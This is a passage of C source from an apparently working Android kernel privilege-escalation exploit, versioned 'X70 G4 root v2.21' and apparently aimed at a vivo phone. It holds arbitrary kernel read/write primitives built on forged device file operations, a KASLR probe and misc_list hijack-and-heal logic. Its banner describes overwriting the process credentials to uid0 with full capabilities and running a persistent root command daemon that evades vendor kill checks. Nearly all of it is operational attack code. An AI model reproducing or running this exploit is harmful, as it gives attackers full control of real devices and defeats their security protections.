 * i.e. all < 0xFFFFFFFF80000000; garbage (ULONG_MAX saturation, small
 * ints, user pointers) fails the window cleanly. Every in-tree caller
 * re-verified inside the window (W+0xB8 / A+8 / chain nodes / rq->curr
 * / cred 0xffffffe6... / LSM heads / kfile / MISC_LIST_HEAD+slide). */
#define G4_TARGET_MIN 0xFFFFFF8000000000ULL
#define G4_TARGET_MAX 0xFFFFFFFF80000000ULL
static int kread(uint64_t target, void *out, size_t len) {
  int64_t pos = (int64_t)(target - (g_W + G4_READAIM_GREQS));
  if (pos < 0) {
    fprintf(stderr, "[bridge] kread pos<0 t=%#llx — ABORT\n",
            (unsigned long long)target);
    return -1;
  }
  if (target < G4_TARGET_MIN || target >= G4_TARGET_MAX) {
    fprintf(stderr, "[bridge] kread target=%#llx outside kernel window "
                    "[%#llx,%#llx) — ABORT (crash-#15/#16 vector)\n",
            (unsigned long long)target,
            (unsigned long long)G4_TARGET_MIN,
            (unsigned long long)G4_TARGET_MAX);
    return -1;
  }
  if (len > 16) {
    /* chunked through the 16B service buffer */
    size_t done = 0;
    while (done < len) {
      size_t n = len - done > 16 ? 16 : len - done;
      if (kread(target + done, (char *)out + done, n) < 0)
        return -1;
      done += n;
    }
    return 0;
  }
  for (int attempt = 0; attempt < G4_OP_RETRY_MAX; attempt++) {
    int res = 0, op_errno = 0;
    int rc = svc_request(SVC_READ, pos, (int)len, NULL, &res, &op_errno,
                         G4_OP_RETRY_BUDGET_MS);
    if (rc == -1) {
      fprintf(stderr, "[bridge] kread handshake timeout t=%#llx — STOP\n",
              (unsigned long long)target);
      return -1;
    }
    if (rc == -2)
      continue;
    if (res == (int)len) {
      memcpy(out, g_svc_buf, len);
      if (attempt)
        fprintf(stderr, "[bridge] kread t=%#llx recovered at attempt %d\n",
                (unsigned long long)target, attempt);
      return 0;
    }
    if (attempt < 4 || attempt == G4_OP_RETRY_MAX - 1)
      fprintf(stderr, "[bridge] kread t=%#llx attempt %d ret=%d errno=%d"
                      " — restage+retry\n",
              (unsigned long long)target, attempt, res, op_errno);
  }
  fprintf(stderr, "[bridge] kread t=%#llx EXHAUSTED %d attempts — window "
                  "never healthy (restage copy drift W'!=W?) — STOP\n",
          (unsigned long long)target, G4_OP_RETRY_MAX);
  return -1;
}
static int kwrite(uint64_t target, const void *in, size_t len) {
  int64_t pos = (int64_t)(target - (g_W + G4_SCRATCH_GREQS));
  if (pos < 0) {
    fprintf(stderr, "[bridge] kwrite pos<0 t=%#llx — ABORT\n",
            (unsigned long long)target);
    return -1;
  }
  if (target < G4_TARGET_MIN || target >= G4_TARGET_MAX) {
    fprintf(stderr, "[bridge] kwrite target=%#llx outside kernel window "
                    "[%#llx,%#llx) — ABORT (crash-#15/#16 vector)\n",
            (unsigned long long)target,
            (unsigned long long)G4_TARGET_MIN,
            (unsigned long long)G4_TARGET_MAX);
    return -1;
  }
  if (len > 16) {
    size_t done = 0;
    while (done < len) {
      size_t n = len - done > 16 ? 16 : len - done;
      if (kwrite(target + done, (const char *)in + done, n) < 0)
        return -1;
      done += n;
    }
    return 0;
  }
  for (int attempt = 0; attempt < G4_OP_RETRY_MAX; attempt++) {
    /* v2.9 write-path canary (run-14 verdict): the write-path W2 hook
     * write set is INFERRED ({0x5A,0x74,0xA8}, +0x20 shift of the
     * observed read-path set), not measured. Before every pwrite, kread
     * the four slots the write itself depends on — each kread is its
     * own fresh victim stage, so the window is template-fresh for the
     * immediately-following pwrite within the same µs-coupled attempt:
     *   W+0x68  T.write   == configfs_write_bin_file+slide (else the
     *                       vfs falls into read_iter-style fallbacks)
     *   W+0x84  byte84    == 0 (write gate)
     *   W+0x88  bin_buffer == W+0x90 (write aim origin)
     *   W+0x90  binsize low32 == -1 (capacity gate)
     * A mismatch means the template did not land / got wrecked — retry
     * with another fresh stage instead of executing a doomed pwrite. */
    {
      uint64_t cw = 0, cb = 0, cs = 0;
      unsigned char c84 = 0xFF;
      if (kread(g_W + 0x68, &cw, 8) < 0 ||
          kread(g_W + 0x84, &c84, 1) < 0 ||
          kread(g_W + 0x88, &cb, 8) < 0 ||
          kread(g_W + 0x90, &cs, 8) < 0) {
        fprintf(stderr, "[bridge] kwrite canary kread fail t=%#llx attempt "
                        "%d — restage+retry\n",
                (unsigned long long)target, attempt);
        continue;
      }
      if (cw != X70_CONFIGFS_WRITE_FILE + g_slide || c84 != 0 ||
          cb != g_W + 0x90 || (cs & 0xFFFFFFFFULL) != 0xFFFFFFFFULL) {
        fprintf(stderr,
                "[bridge] kwrite canary MISMATCH t=%#llx attempt %d: "
                "write=%#llx b84=%u binbuf=%#llx binsz=%#llx — restage+retry\n",
                (unsigned long long)target, attempt,
                (unsigned long long)cw, (unsigned)c84,
                (unsigned long long)cb, (unsigned long long)cs);
        continue;
      }
    }
    int res = 0, op_errno = 0;
    int rc = svc_request(SVC_WRITE, pos, (int)len, in, &res, &op_errno,
                         G4_OP_RETRY_BUDGET_MS);
    if (rc == -1) {
      fprintf(stderr, "[bridge] kwrite handshake timeout t=%#llx — STOP\n",
              (unsigned long long)target);
      return -1;
    }
    if (rc == -2)
      continue;
    if (res == (int)len) {
      if (attempt)
        fprintf(stderr, "[bridge] kwrite t=%#llx recovered at attempt %d\n",
                (unsigned long long)target, attempt);
      return 0;
    }
    if (attempt < 4 || attempt == G4_OP_RETRY_MAX - 1)
      fprintf(stderr, "[bridge] kwrite t=%#llx attempt %d ret=%d errno=%d"
                      " — restage+retry\n",
              (unsigned long long)target, attempt, res, op_errno);
  }
  fprintf(stderr, "[bridge] kwrite t=%#llx EXHAUSTED %d attempts — window "
                  "never healthy (restage copy drift W'!=W?) — STOP\n",
          (unsigned long long)target, G4_OP_RETRY_MAX);
  return -1;
}
static uint64_t kread64(uint64_t target, int *err) {
  uint64_t v = 0;
  *err = kread(target, &v, 8);
  return v;
}

/* v2.21d WEDGE GUARD (run-36 + boot23 relbl hang): the bridge ops
 * (kread/kwrite) on a wedged victim can wedge the CALLING thread too
 * (victim R-state spin, main never returns — mwysc channel frozen,
 * KILL-FREE-WEDGE, only adb reboot recovers). Guard shape: a helper
 * thread sleeps the budget; if the op thread is still in the op when
 * the fuse fires, we force-unstick the channel by clearing g_svc_req
 * (victim's next loop iteration sees 0 = no op pending, main's spin
 * exits) and mark g_wedge_hit so the op wrapper reports and SKIPS
 * further bridge traffic this command. The victim stays parked (fd
 * leaked, park discipline unchanged) — we just stop talking to a
 * dead bridge instead of freezing on it. */
static atomic_int g_wedge_hit;       /* 1 = bridge wedged this cmd */
static atomic_int g_op_alive;        /* 1 = an op is in-flight */
static atomic_int g_op_fuse;         /* 1 = fuse fired for current op */

static void *wedge_fuse_thread(void *arg) {
  uint32_t budget_ms = *(uint32_t *)arg;
  usleep((useconds_t)budget_ms * 1000u);
  if (atomic_load(&g_op_alive)) {
    atomic_store(&g_op_fuse, 1);
    atomic_store(&g_wedge_hit, 1);
    /* unstick: no-op the pending request so the spinner loops free */
    atomic_store(&g_svc_req, 0);
    atomic_store(&g_svc_restage, 2); /* anomaly: result must be ignored */
  }
  return NULL;
}

/* guarded one-shot: run fn under a wedge fuse. fn must be a quick
 * userspace step (the kread/kwrite themselves do their own retry
 * budgets). Returns 0 ok, -1 wedged. */
static int wedge_guard_run(void (*fn)(void), uint32_t budget_ms) {
  pthread_t fuse;
  atomic_store(&g_op_alive, 1);
  atomic_store(&g_op_fuse, 0);
  if (pthread_create(&fuse, NULL, wedge_fuse_thread, &budget_ms) != 0) {
    atomic_store(&g_op_alive, 0);
    fn();
    return atomic_load(&g_wedge_hit) ? -1 : 0;
  }
  fn();
  atomic_store(&g_op_alive, 0);
  pthread_join(fuse, NULL);
  return atomic_load(&g_op_fuse) ? -1 : 0;
}

/* v2.17: WNOHANG 轮询收割 — 杀者劫走子进程时 waitpid(0) 会永挂;
 * 10s 上限, 未收割标 cst=-1 (子进程仍活或被劫, 父进程死亡由心跳
 * 缺失暴露)。 */
/* v2.18: waitpid_v217 retired — no fork, no exec, no children */


static int pick_bridge_device(void) {
  /* run-1 lesson: /dev/zero is major 1 (mem) on this device, NOT misc.
   * v2.2 (run-8 lesson): the bridge node choice is security-relevant.
   * /dev/mali0 (misc 10,89, gpu_device label) OPENs fine but every
   * pread/pwrite/ioctl on it gets EPERM from the device security layer
   * for the shell domain — the same check sits in rw_verify_area ->
   * security_file_permission on EVERY bridge kread/kwrite, so run-8's
   * forged fops never got a chance to run (verified with plain `dd`,
   * no exploit involved; ion reaches its real f_op and returns EINVAL).
   * /dev/ion = misc 10,123 pread=pwrite=EINVAL ioctl=ENOTTY — the
   * security layer lets read+write through to f_op. ion is now FIRST;
   * mali0/memp stay as last-resort fallbacks behind the pre-screen.
   * minor is read from the node's rdev at runtime — never hardcoded. */
  const char *dev_candidates[G4_DEV_CANDIDATES] = {
      "/dev/ion", "/dev/mali0", "/dev/memp"};
  struct stat st;
  for (int i = 0; i < G4_DEV_CANDIDATES; i++) {
    if (stat(dev_candidates[i], &st) == 0 && major(st.st_rdev) == 10) {
      /* v2.2 security pre-screen: probe the REAL f_op first. A node whose
       * real read/write/ioctl gets EPERM is a security-denied node — the
       * forged fops would be equally denied later (same hook, same inode).
       * EINVAL/ENOTTY/EBUSY/ENOSYS all mean the syscall reached the f_op
       * layer: security passed. Only EPERM disqualifies a node. */
      int tfd = open(dev_candidates[i], O_RDWR);
      if (tfd < 0) {
        fprintf(stderr, "[main] pre-screen open %s errno=%d — skip\n",
                dev_candidates[i], errno);
        continue;
      }
      char tbuf[8];
      errno = 0;
      pread64(tfd, tbuf, sizeof(tbuf), 0);
      int rerr = errno;
      errno = 0;
      pwrite64(tfd, tbuf, sizeof(tbuf), 0);
      int werr = errno;
      close(tfd);
      if (rerr == EPERM || werr == EPERM) {
        fprintf(stderr,
                "[main] pre-screen %s read/write EPERM(r=%d w=%d) — "
                "security-denied node, skip\n",
                dev_candidates[i], rerr, werr);
        continue;
      }
      g_forge_minor = minor(st.st_rdev);
      fprintf(stderr,
              "[main] bridge node %s misc minor %u (pre-screen r=%d w=%d)\n",
              dev_candidates[i], g_forge_minor, rerr, werr);
      /* pre-open the node BEFORE stamp so the open() after consume is the
       * only file operation in the danger window */
      g_bridge_fd = open(dev_candidates[i], O_RDWR);
      if (g_bridge_fd < 0) {
        fprintf(stderr, "[main] pre-open %s errno=%d — stop\n",
                dev_candidates[i], errno);
        return -1;
      }
      g_bridge_node = dev_candidates[i];
      return 0;
    }
  }
  fprintf(stderr, "[main] no misc /dev node found — stop\n");
  return -1;
}

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  /* v2.13 (run-18 verdict): detach from any controlling terminal
   * and ignore the session-teardown signals — the adb launcher
   * session dies immediately after backgrounding us and its SIGHUP
   * group-kill reached the process despite nohup; a root-cred
   * process that exits would also sweep the LEAKed bridge fd
   * through exit_files (run-18 crash #13). We never exit. */
  setsid();
  /* v2.15: 信号 MASK 化 — 不再静默丢弃殊殺信号。被 mask 的信号在服务
   * 循环里由 sigtimedwait 非阻塞收割打印 (杀者现形, 发送者
   * pid/uid 落盘)。SIGPIPE 仍 SIG_IGN (stderr 写断管道家常态) */
  sigset_t g_sigset;
  sigemptyset(&g_sigset);
  sigaddset(&g_sigset, SIGHUP);
  sigaddset(&g_sigset, SIGINT);
  sigaddset(&g_sigset, SIGQUIT);
  sigaddset(&g_sigset, SIGTERM);
  sigaddset(&g_sigset, SIGUSR1);
  sigaddset(&g_sigset, SIGUSR2);
  pthread_sigmask(SIG_BLOCK, &g_sigset, NULL);
  signal(SIGPIPE, SIG_IGN);
  signal(SIGTSTP, SIG_IGN);
  signal(SIGTTIN, SIG_IGN);
  signal(SIGTTOU, SIG_IGN);

  /* v2.1 (run-7 lesson): 60% of the on-device trail was lost when the
   * adb pipe died (USB churn) — the binary ran orphaned and every
   * stderr print went nowhere. Mirror fd 1/2 into a local file with
   * O_SYNC so even an IABT panic leaves the trail on /data. */
  {
    int lf = open("/data/local/tmp/g4_root_v221e.log",
                  O_WRONLY | O_CREAT | O_TRUNC | O_SYNC, 0644);
    if (lf >= 0) {
      dup2(lf, 1);
      dup2(lf, 2);
      if (lf > 2) close(lf);
      fprintf(stderr, "[log] mirrored to /data/local/tmp/g4_root_v221e.log\n");
    } else {
      fprintf(stderr, "[log] local mirror open errno=%d (pipe only)\n", errno);
    }
  }
  /* v2.16: 通道文件 shell 域预打开 (run-21b #4 判决的杀者对策):
   * vivo 对 uid0 进程触碰 /data/local/tmp 的 open (run-20b, 7ms 内
   * 死) 与 inotify_add_watch (run-21b#4, ~2s 死, wfd=-1 拒绝) 均同步
   * 处决; shell 域同调用全正常; pause 零 syscall 5h 存活。uid0 后
   * 一切通道操作只用这些预开 fd (read/write/lseek/ftruncate 全 fd
   * 级, 与已证安全的 uid0 日志写同构), 零路径解析零 inotify。
   * v2.16b (run-22 现场修正): vivo 禁 shell 域 mkfifo (EACCES 实测,
   * adb mkfifo 同拒) — fifo 方案降级为普通文件轮询: shell 域
   * pre-create mwysc.cmd + 预开读 fd; 外部 echo > mwysc.cmd 覆写
   * (写端是外部 shell 进程的事); daemon 每 10s lseek+read 该 fd
   * (纯 fd 操作)。时延上限 = 轮询周期, su 使用无碍。 */
  unlink("/data/local/tmp/mwysc.cmd");
  unlink("/data/local/tmp/mwysc.out");
  if (mkfifo("/data/local/tmp/mwysc.cmd", 0666) && errno != EEXIST)
    fprintf(stderr, "[svc] mkfifo errno=%d — fifo denied, falling back "
                    "to pre-opened regular-file poll channel\n", errno);
  g_out_fd = open("/data/local/tmp/mwysc.out",
                 O_WRONLY | O_CREAT | O_TRUNC | O_SYNC, 0644);
  /* v2.21e run58j crash#46 field fix: a poison root-owned mwysc.cmd
   * (full-cap daemon mkfifo'd it, vivo DAC guard then denies every open —
   * including the daemon's own and adb shell's rm/mv) survives across
   * reboots on f2fs and permanently kills the channel. Fallback: try
   * mwysc2.cmd / mwysc3.cmd — fresh nodes the daemon can create+open. */
  {
    static const char *cmd_names[] = {
      "/data/local/tmp/mwysc.cmd", "/data/local/tmp/mwysc2.cmd",
      "/data/local/tmp/mwysc3.cmd", NULL};
    for (int ci = 0; cmd_names[ci]; ci++) {
      g_cmd_fd = open(cmd_names[ci], O_RDONLY | O_CREAT | O_NONBLOCK, 0644);
      fprintf(stderr, "[svc] cmd channel try '%s' -> fd=%d\n",
              cmd_names[ci], g_cmd_fd);
      if (g_cmd_fd >= 0) {
        g_cmd_name = cmd_names[ci];
        break;
      }
    }
  }
  g_status_fd = open("/proc/self/status", O_RDONLY);
  /* v2.20: privileged pre-open in the SHELL domain (uid0 open is the
   * kill surface, run-25). pstore names appear at boot; try the
   * usual suspects. kallsyms is always there. */
  g_ksym_fd = open("/proc/kallsyms", O_RDONLY);
  {
    static const char *ps_names[] = {
      "/sys/fs/pstore/console-ramoops",
      "/sys/fs/pstore/console-ramoops-0", NULL};
    for (int pi = 0; ps_names[pi]; pi++) {
      g_pstore_fd = open(ps_names[pi], O_RDONLY);
      if (g_pstore_fd >= 0) {
        fprintf(stderr, "[svc] pstore pre-open: %s fd=%d\n",
                ps_names[pi], g_pstore_fd);
        break;
      }
    }
  }
  /* r9: partition nodes pre-opened in the SHELL domain (uid0 open is
   * the kill face — runs 37/41). fd survives privesc; lseek+read work
   * with no open() in the root phase. */
  g_expdb_fd = open("/dev/block/sdc4", O_RDONLY);
  g_boot_fd = open("/dev/block/sdc48", O_RDONLY);
  fprintf(stderr, "[svc] r9 partition pre-open (shell domain): "
                  "expdb_fd=%d boot_fd=%d\n", g_expdb_fd, g_boot_fd);
  fprintf(stderr, "[svc] priv pre-open (shell domain): ksym_fd=%d "
                  "pstore_fd=%d\n", g_ksym_fd, g_pstore_fd);
  fprintf(stderr, "[svc] pre-open (shell domain): cmd_fd=%d keep=%d "
                  "out_fd=%d status_fd=%d\n",
          g_cmd_fd, g_cmd_keep, g_out_fd, g_status_fd);
  fprintf(stderr, "[t=%llums] X70 G4 root v2.21b start pid=%d\n",
          (unsigned long long)(mono_ns() / 1000000ull), (int)getpid());
  fprintf(stderr,
      "  run-19: G4 PASS. v2.14 turns the parked daemon into a usable\n"
      "  su: fifo command channel (pre-opened in shell domain) — write\n"
      "  a command to\n"      "  /data/local/tmp/mwysc.cmd, the root daemon forks and execs\n"
      "  /system/bin/sh -c <cmd> (cred inherited: uid0+full caps; vivo\n"
      "  exec gates proven uid0-transparent at instruction level; child\n"
      "  exit only decrements the bridge fd refcount — release never\n"
      "  loads). Output + ===DONE=== marker in /data/local/tmp/mwysc.out\n"
      "  v2.19: REAL PERMISSION OPS — new op: cat <path>: uid0\n"
      "  open+read of a /proc//sys file, content streamed into mwysc.out\n"
      "  (run-19 proved /proc open+read safe 5h+; /data/local/tmp open\n"
      "  is the kill surface — denied). That IS root file access.\n"
      "  v2.15: bridge fd f_op rewritten to null_fops in-kernel after\n"
      "  cred — exit paths all safe; LEAK discipline retired; channel\n"
      "  renamed mwysc (gate1 blacklist matches basename==su exactly)\n"
      "  Recap run-18: getuid()=0 PRINTED in userspace — privesc achieved; the\n"
      "  pre-pause readback tail then died (exit_files swept the LEAKed\n"
      "  bridge fd, crash #13). v2.13: verdict+pause IMMEDIATELY after\n"
      "  getuid, setsid+sigign armor, CapEff read by external /proc\n"
      "  observer. Recap run-17: primitive chain 100%% PASS (heal/task/cred\n"
      "  green, uid0+full caps verified in-kernel). Remaining close crash\n"
      "  root-caused: fput is a DEFERRED task_work, so the µs release\n"
      "  sentinel cannot cover it — v2.12 LEAKs the fd and parks forever\n"
      "  (release never loaded; root daemonized in-process).\n"
      "  run-16 verdict recap: read path size was 0x7B (count-qword stamp bug,\n"
      "  six generations latent) — FIXED with one full-qword store; safe_stop\n"
      "  close now guarded by a release-slot sentinel (run-16 crash #11).\n"
      "  Prior banner (run-15 write-primitive proof) still holds:\n"
      "  (pwrite memcpy dst = selinux_state+1+slide byte-exact, 1 byte,\n"
      "  full SyS_pwrite64->configfs chain) — the ONLY failure was the\n"
      "  target page being runtime read-only (ro_after_init). selinux\n"
      "  branch CLOSED permanently. v2.10: write only WRITABLE targets —\n"
      "  (1) heal misc_list head.next FIRST (.data, writable, mandatory);\n"
      "  (2) task locate via rq->curr shortcut (+ init_task walk fallback);\n"
      "  (3) cred in-place overwrite (heap, writable: uid family zero +\n"
      "  all five cap qwords = ~0); (4) close sentinel W+0xB8==0; (5)\n"
      "  readback group runs WITHOUT execve (Z-series unknown): direct\n"
      "  getuid()/geteuid() syscalls + /proc/self/status open+read (no\n"
      "  system(), no fork+exec); getenforce reported via kread of the\n"
      "  RO selinux byte (honest report; Enforcing expected on this\n"
      "  build). STOP-LINE: stamp -1/99; sched_setattr ret=0; bridge\n"
      "  open>=0; restage==1 per attempt; verify fn pair + binsize=-1 +\n"
      "  release==0; head heal BEFORE any /proc/misc readback; victim\n"
      "  parked while bridge fd open; close VERIFIED release==0; 20s\n"
      "  stamp / 100ms budget / 600s park fuse; failed boot=STOP.\n");

  /* comm marker for task walk */
  if (prctl(PR_SET_NAME, G4_COMM_MARKER, 0, 0, 0))
    fprintf(stderr, "[main] prctl setname errno=%d (continue)\n", errno);
  else
    fprintf(stderr, "[main] comm marker set: %s\n", G4_COMM_MARKER);

  {
    /* v2.6 (run-11/12c/12d pstore forensics): victim on cpu5 = the
     * axi/wlan HIF-ISR storm home ("-(5) mtk_axi_interrupt / [wlan] In
     * HIF ISR" all over pstore). Those IRQ frames descend the victim's
     * kernel stack BELOW the pt_regs band into our window and rewrite
     * it: run-12d crash snapshot had W+0x00..0x28 = module pointers and
     * T.open@W+0xC0 = a user pointer — the SAME pollution hit in all
     * three crash runs (never random). Pick a QUIET core instead:
     * victim = the lowest allowed small core, ctrl = next one. cpu5
     * (wlan home) and cpu4 (crash core, radio-adjacent) are avoided.
     * Selection intersects /proc/self/status Cpus_allowed so stayon's
     * big cores (cpu6/7, shell-forbidden in run-12b) can't be picked. */
    cpu_set_t allowed;
    CPU_ZERO(&allowed);
    if (sched_getaffinity(0, sizeof(allowed), &allowed))
      fprintf(stderr, "[main] sched_getaffinity errno=%d (continue)\n",
              errno);
    int online[8], n = 0;
    {
      FILE *f = fopen("/sys/devices/system/cpu/online", "r");
      if (f) {
        char buf[64] = {0};
        if (fgets(buf, sizeof(buf), f)) {
          int a = 0, b = 0;
          if (sscanf(buf, "%d-%d", &a, &b) == 2)
            for (int c = a; c <= b && c < 8; c++) online[n++] = c;
          else
            for (char *p = buf; *p; p++)
              if (*p >= '0' && *p <= '7') online[n++] = *p - '0';
        }
        fclose(f);
      }
    }
    int pool[8], np = 0;
    for (int i = 0; i < n; i++)
      if (CPU_ISSET(online[i], &allowed)) pool[np++] = online[i];
    /* quiet preference (fixed order): 3, 2, 1, 0, 5, 4, 6, 7 —
     * lowest-index allowed small cores first; cpu5/4 last resorts. */
    static const int pref[8] = {3, 2, 1, 0, 5, 4, 6, 7};
    int victim = -1, ctrl = -1;
    for (int pi = 0; pi < 8 && victim < 0; pi++)
      for (int j = 0; j < np; j++)
        if (pool[j] == pref[pi]) { victim = pool[j]; break; }
    for (int pi = 0; pi < 8 && ctrl < 0; pi++)
      for (int j = 0; j < np; j++)
        if (pool[j] == pref[pi] && pool[j] != victim) { ctrl = pool[j]; break; }
    if (np >= 2 && victim >= 0 && ctrl >= 0) {
      g_cpu_victim = victim;
      g_cpu_ctrl = ctrl;
    }
    fprintf(stderr, "[main] online cpus=%d allowed=%d victim_cpu=%d "
                    "ctrl_cpu=%d (quiet-core pick)\n",
            n, np, g_cpu_victim, g_cpu_ctrl);
  }
  if (g_cpu_ctrl >= 0) {
    cpu_set_t cs;
    CPU_ZERO(&cs);
    CPU_SET(g_cpu_ctrl, &cs);
    if (sched_setaffinity(0, sizeof(cs), &cs))
      fprintf(stderr, "[main] ctrl setaffinity errno=%d (continue)\n", errno);
    else
      fprintf(stderr, "[main] ctrl pinned cpu%d\n", g_cpu_ctrl);
  }

  if (pick_bridge_device() < 0) {
    close(g_bridge_fd);
    return 3;
  }

  if (perf_kaslr_probe() < 0) {
    fprintf(stderr, "[main] KASLR unresolved — abort before staging\n");
    close(g_bridge_fd);
    return 3;
  }
  fprintf(stderr, "[main] slide=%#llx\n", (unsigned long long)g_slide);
  if (argc > 1 && !strcmp(argv[1], "--dry")) {
    fprintf(stderr, "[main] --dry: stopping after KASLR (no futex staging)\n");
    close(g_bridge_fd);
    return 0;
  }

  pthread_t waiter, owner;
  pthread_create(&waiter, NULL, victim_thread, NULL);
  pthread_create(&owner, NULL, owner_thread, NULL);

  if (!ghostlock_trigger()) {
    fprintf(stderr, "[main] GhostLock failed — no stamp, exiting\n");
    atomic_store(&g_done, 1);
    pthread_join(waiter, NULL);
    close(g_bridge_fd);
    return 3;
  }

  int sd = 0;
  {
    /* stamp wait budget: probe (12s cap) + geo + setsockopt must all fit;
     * if this fires, the victim has NOT stamped — but it may STILL be
     * pre-stamp in the probe (run-4 lesson). On timeout we set g_done so
     * the victim's stamp path aborts cleanly (g_done checked before
     * park; probe cap guarantees bounded lifetime). */
    uint64_t t0 = mono_ns();
    while ((sd = atomic_load(&g_stamp_done)) == 0) {
      if (mono_ns() - t0 > 20000000000ull) break;
      __asm volatile("yield");
    }
  }
  if (sd != 1) {
    fprintf(stderr, "[t=%llums][main] stamp_done=%d (abort/timeout) — no consume\n",
            (unsigned long long)(mono_ns() / 1000000ull), sd);
    atomic_store(&g_done, 1);
    pthread_join(waiter, NULL);
    close(g_bridge_fd);
    return 3;
  }

  /* consume — policy-only sched_setattr, run-12-proven walk */
  struct x70_attr at;
  memset(&at, 0, sizeof(at));
  at.size = 48;
  at.sched_policy = 0 /* SCHED_NORMAL */;
  at.sched_nice = 0;
  errno = 0;
  long cr = syscall(SYS_sched_setattr, atomic_load(&g_victim_tid), &at, 0);
  int cen = errno;
  fprintf(stderr, "[t=%llums][main] sched_setattr(victim, NORMAL n0) ret=%ld errno=%d\n",
          (unsigned long long)(mono_ns() / 1000000ull),
          cr, cen);
  if (cr != 0) {
    fprintf(stderr, "[main] orchestration failure — window intact, exit\n");
    atomic_store(&g_done, 1);
    pthread_join(waiter, NULL);
    close(g_bridge_fd);
    return 3;
  }
  if (!atomic_load(&g_geo_ok)) {
    fprintf(stderr, "[main] geo gate failed — no bridge\n");
    atomic_store(&g_done, 1);
    pthread_join(waiter, NULL);
    close(g_bridge_fd);
    return 3;
  }

  /* DANGER WINDOW opens here: head.next = forge; non-matching misc opens
   * panic. v2.8 (run-13 verdict): the OPEN syscall runs on MAIN — its
   * 0x3F0-deep frame chain lands on main's own stack and cannot touch
   * the victim's window; the victim stages (yield-first) and publishes,
   * main opens immediately after, so the stage-to-open gap is a
   * spin-observe + open (µs-scale, far below the CFS tick). run-11/12c/
   * 12d/12f all proved main-side open walks the forge fine — their
   * crashes were the schedule() wrecker between copy and open, which
   * the yield-first stage closes. The kread/kwrite below stay
   * victim-side (336-deep chains, zero window contact). */
  uint64_t W = g_W;
  uint64_t A = MISC_LIST_HEAD + g_slide;
  int bfd = -1;
  if (svc_bridge_open(&bfd) < 0) {
    fprintf(stderr, "[main] svc bridge open failed — head still hijacked!"
                    "        attempting head heal via pre-opened fd is "
                    "impossible (real fops) — device may panic on next "
                    "misc open; STOP\n");
    atomic_store(&g_done, 1);
    pthread_join(waiter, NULL);
    close(g_bridge_fd);
    return 4;
  }
  int real_bfd = g_bridge_fd;   /* pre-opened real-fops fd, for verify */
  g_bridge_fd = bfd;            /* OUR fd: opened by MAIN; the victim's
                                 * svc pread/pwrite use the fd number
                                 * (shared fd table, g_svc_br_fd set in
                                 * svc_bridge_open) */
  fprintf(stderr, "[t=%llums][main] bridge fd=%d (main-side open after "
                  "victim stage; real fd=%d held, svc ops=%d)\n",
          (unsigned long long)(mono_ns() / 1000000ull), bfd, real_bfd,
          atomic_load(&g_svc_served));

  /* (STAGE 2b freshen removed — every kread/kwrite below is its own
   * fresh victim-side yield+restage+op, so a separate freshen handshake
   * is redundant.) */

  /* verify the bridge: fn pair (window W+0x60/0x68 via read aim T — v2.9
   * relocated slots, both in the run-14-proven clean zone), binsize int
   * (W+0x90 low32 == -1), release slot (W+0xB8 == 0). Any miss = NOT our
   * forged machinery — stop. */
  {
    uint64_t rr = 0, ww = 0;
    int e1 = kread(W + 0x60, &rr, 8), e2 = kread(W + 0x68, &ww, 8);
    uint64_t bs = 0, rel = 0;
    int e3 = kread(W + 0x90, &bs, 8), e4 = kread(W + 0xB8, &rel, 8);
    fprintf(stderr,
            "[bridge] verify read=%#llx write=%#llx (e=%d/%d)\n"
            "[bridge] verify binsize q=%#llx (e=%d) release=%#llx (e=%d)\n",
            (unsigned long long)rr, (unsigned long long)ww, e1, e2,
            (unsigned long long)bs, e3, (unsigned long long)rel, e4);
    if (e1 || e2 || rr != X70_CONFIGFS_READ_FILE + g_slide ||
        ww != X70_CONFIGFS_WRITE_FILE + g_slide) {
      /* run-14 lesson: the fn-pair miss means either REAL fops or OUR fd
       * with a wrecked window — close() cannot be trusted either way in
       * the deferred-surgery era (fput is a deferred task_work; run-16
       * crash #11 + run-28 crash #16). v2.21b-r2: NEVER close/exit on a
       * post-open failure — LEAK the fd and park forever (crash-#16
       * discipline). The misc_list head is STILL HIJACKED here (heal not
       * reached) — foreign misc opens during the park are a live hazard
       * (danger window 1); logged, accepted — strictly no worse than the
       * old close+exit path which left the same hijack AND crashed. */
      fprintf(stderr, "[bridge] VERIFY FAILED (fn pair) — LEAK bfd, PARK "
                      "(head still hijacked — hazard logged, no exit)\n");
      goto safe_stop_leak;
    }
    if ((bs & 0xFFFFFFFFULL) != 0xFFFFFFFFULL) {
      fprintf(stderr, "[bridge] VERIFY FAILED (binsize=%#llx != -1) — "
                      "restage missed the window; write gate closed; LEAK "
                      "bfd, safe_stop\n", (unsigned long long)bs);
      goto safe_stop_leak;
    }
    if (e4 || rel != 0) {
      fprintf(stderr, "[bridge] VERIFY FAILED (release=%#llx != 0) — "
                      "close(bfd) would IABT; LEAK bfd, safe_stop\n",
              (unsigned long long)rel);
      goto safe_stop_leak;
    }
    fprintf(stderr, "[t=%llums][bridge] VERIFY PASS — fn pair + binsize=-1 + "
                    "release=0\n",
            (unsigned long long)(mono_ns() / 1000000ull));
  }

  /* v2.10 (run-15 verdict): the selinux write blocks are GONE — the
   * target page is runtime read-only (ISS=0x4f level-3 write fault,
   * pstore-proven byte-exact addressing). The FIRST write of the run is
   * now the misc_list head heal itself: .data, always writable, and the
   * one write we cannot skip anyway. The run-15 pstore already proved the
   * full write machinery (canary + pwrite + simple_write_to_buffer), so
   * a successful heal doubles as the write-path confirmation on a
   * WRITABLE target. */
  /* heal misc_list: backward walk from head.prev (untouched by erase).
   * cur = *(A+8); while (*(cur+8) != A) cur = *(cur+8);  D1 = cur.
   * restore *(A) = D1. Empty original list: *(A+8)==A -> cur==A, loop
   * skipped, restore self-pair. */
  {
    int err = 0;
    uint64_t dn = kread64(A + 8, &err);
    if (err) goto bridge_fail;
    fprintf(stderr, "[t=%llums][heal] head.prev=%#llx (Dlast)\n",
            (unsigned long long)(mono_ns() / 1000000ull),
            (unsigned long long)dn);
    uint64_t cur = dn;
    for (int hops = 0; hops < 4096; hops++) {
      uint64_t prev = kread64(cur + 8, &err);
      if (err) goto bridge_fail;
      if (prev == A) break;           /* cur is D1 */
      cur = prev;
    }
    fprintf(stderr, "[heal] D1(list)=%#llx — restoring head.next\n",
            (unsigned long long)cur);
    if (kwrite(A, &cur, 8) < 0) goto bridge_fail;
    uint64_t chk = kread64(A, &err);
    if (err || chk != cur) goto bridge_fail;
    fprintf(stderr, "[heal] misc_list healed: head.next=%#llx (verify ok)\n",
            (unsigned long long)chk);
  }
